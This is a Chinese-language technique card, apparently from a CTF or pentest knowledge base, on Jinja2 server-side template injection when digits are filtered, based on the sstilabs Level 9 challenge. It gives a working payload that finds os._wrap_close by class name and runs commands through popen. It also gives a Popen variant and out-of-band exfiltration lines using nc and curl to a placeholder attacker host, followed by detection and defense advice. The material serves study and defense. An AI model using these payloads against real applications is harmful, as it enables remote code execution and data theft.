---
id: web-python-ssti-jinja2-subclass-loop-name-match-no-index
title: Jinja2 SSTI 数字被禁且造数过滤器不可用时：for 循环遍历 object 子类按 __name__ 匹配 _wrap_close 免下标直接调用 popen
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-subclass-loop-name-match
tags:
- jinja2
- ssti
- flask
- waf-bypass
- subclasses
- loop
- digit-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V924
  verified_at: '2026-11-17T20:23:07+08:00'
  notes: 已对照原文与6张图核对：Level 9 WAF 仅禁 0-9，原文 payload {%for i in ''.__class__.__base__.__subclasses__()%}{%if i.__name__ =='_wrap_close'%}{%print i.__init__.__globals__['popen']('cat flag').read()%}{%endif%}{%endfor%} 与卡片一致；img01-04 佐证 dict|join、lipsum|string|list、index/pop 知识点，img05/06 佐证第3关带外，Level 9 本身无成功回显截图故 confidence medium 合理。与 subclasses-index-rce（枚举 loop.index0 后按数字索引）和 length-arithmetic（|length 乘加造数 139）非同一条链，dedup 理由成立；全库无其他按 __name__ 匹配的 Jinja2 SSTI 卡。未验证点：未本机复跑；『常见连带禁 length/count』为作者合理外推，原文仅禁数字；CTF 靶场无组件版本，未设 versions。
url: /docs/web/python/ssti/web-python-ssti-jinja2-subclass-loop-name-match-no-index/
draft: false
kb_aliases:
- for 循环匹配 _wrap_close
- 免数字子类定位
- 无下标子类利用
- sstilabs Level 9 循环解法
- subclass loop name match
---

## 一句话结论

当 WAF 禁掉数字 `0-9`（常见连带禁掉 `length`/`count` 等造数过滤器）时，可以完全不构造子类下标：用 `{%for i in ''.__class__.__base__.__subclasses__()%}{%if i.__name__ =='_wrap_close'%}` 遍历当前解释器已加载的类，按类名匹配到 `os._wrap_close` 后直接经 `i.__init__.__globals__['popen'](...)` 执行命令，全程不出现数字、数字下标和造数过滤器。

## 原理

- `object.__subclasses__()` 返回当前解释器已加载的直接子类列表，其顺序与下标随 Python 版本、已导入模块而变化，硬编码他人环境的下标容易失效；类名匹配则只依赖 `os._wrap_close` 这个类本身存在。
- Jinja2 的 `{%for%}`/`{%if%}` 语句块在渲染期执行 Python 级迭代与字符串比较，`i.__name__` 就是类名字符串；匹配成功后 `i.__init__.__globals__` 是该类方法所属模块的全局命名空间，`os._wrap_close` 对应 os 模块，其中必有 `popen`。
- 整个 payload 的源码只含字母、引号、点号、中括号与 `{% %}` 定界符，不含任何 `[0-9]` 字符，因此按正则 `[0-9]` 匹配数字的黑名单无法命中；也不使用 `|length`、`|count`、`chr` 等造数手段，因此在「数字 + 造数过滤器一起禁」的场景仍然可用。
- Flask 应用启动后通常已导入 os / subprocess，`_wrap_close` 一般存在于子类列表中；若不存在，可把匹配名换成 `Popen` 并直接实例化，或先打印类名清单定位。
- 与「长度算术造数」相比：后者需要先知道目标索引并把它算出来；本方案的思路是绕开索引概念本身，代价是 payload 更长、依赖 `{%for%}`/`{%if%}`/`print` 语句块与类名字面量可用。

## 触发条件

- 存在 Jinja2/Flask SSTI，未启用 `SandboxedEnvironment`，且允许 `{% %}` 语句块（`{%for%}`、`{%if%}`、`{%print%}` 或 `{%set%}`）。
- WAF 黑名单包含 `[0-9]`，或不允许出现任何数字；通常同时禁用了 `length`/`count` 这类造数过滤器。
- 类名用到的 `_wrap_close`（下划线）、引号、点号、中括号未被过滤；若下划线或点号也被禁，需要先按字符集派生方式拼出类名或用 `|attr` 链，本方案不再直接成立。
- 目标解释器已加载 `os` 模块（Flask 应用通常满足）。

## 利用步骤

1. `{{7*7}}` 被拦、`{{'aa'|length}}` 也被拦时，确认数字及其常见造数过滤器都在黑名单里。
2. 提交 for-if-print 载荷，`{%print ...%}` 回显 `popen` 结果。
3. 若无回显，把 `popen` 参数换成带外命令（如 `cat flag|nc ATTACKER 80`、`curl http://\`cat flag\`.dnslog`）。
4. 若 `_wrap_close` 未命中（某些精简环境），把条件换成 `Popen` 并直接实例化：`i('cat flag',shell=True,stdout=-1).communicate()`，或先用能回显的数字/枚举方式打印全部类名再定方案。

## PoC

```jinja2
{%for i in ''.__class__.__base__.__subclasses__()%}{%if i.__name__ =='_wrap_close'%}{%print i.__init__.__globals__['popen']('cat flag').read()%}{%endif%}{%endfor%}
```

`'cat flag'` 可按需替换为带外命令；`''.__class__.__base__` 也可换成任意已加载类型（如 `[]`、`0` 不可用时的其它字面量）的 `.__class__.__base__`。

## 变体与关联

- 关联：[[web-python-ssti-jinja2-subclasses-index-rce]]（先枚举 `loop.index0` 与 `__name__` 再按索引取类的常规方案）、[[web-python-ssti-jinja2-length-arithmetic-number-construction]]（同一关用 `|length` 乘加构造索引的另一解法）、[[web-python-ssti-jinja2-flask-globals-rce]]（不经子类、经全局函数 `__globals__` 的短链）。
- 变体：匹配名换成 `catch_warnings`、`Popen`、`FileLoader` 等常用 gadget 类；`{%if%}` 内条件可用 `in` 判断类名片段以容错不同类名。
- 边界：`_`、`.`、引号或 `{%` 也被禁时，需回到字符集派生与 `|attr` 拼接方案；for/if 语句块被禁用时只能走表达式链。

## 检测与防御

- 检测：请求中出现 `__subclasses__` 与 `__name__`/`_wrap_close` 组合、`{%for%}`/`{%if%}` 语句块；响应耗时异常（遍历数百子类）；模板响应泄出命令输出。
- 防御：禁止用户输入进入模板源码；使用 `SandboxedEnvironment` 并拦截 `__subclasses__`/`__globals__`；WAF 从字符黑名单升级为语法级检测（语句块 + 属性遍历组合）；最小权限运行，限制 Web 进程读取 flag 与出网。
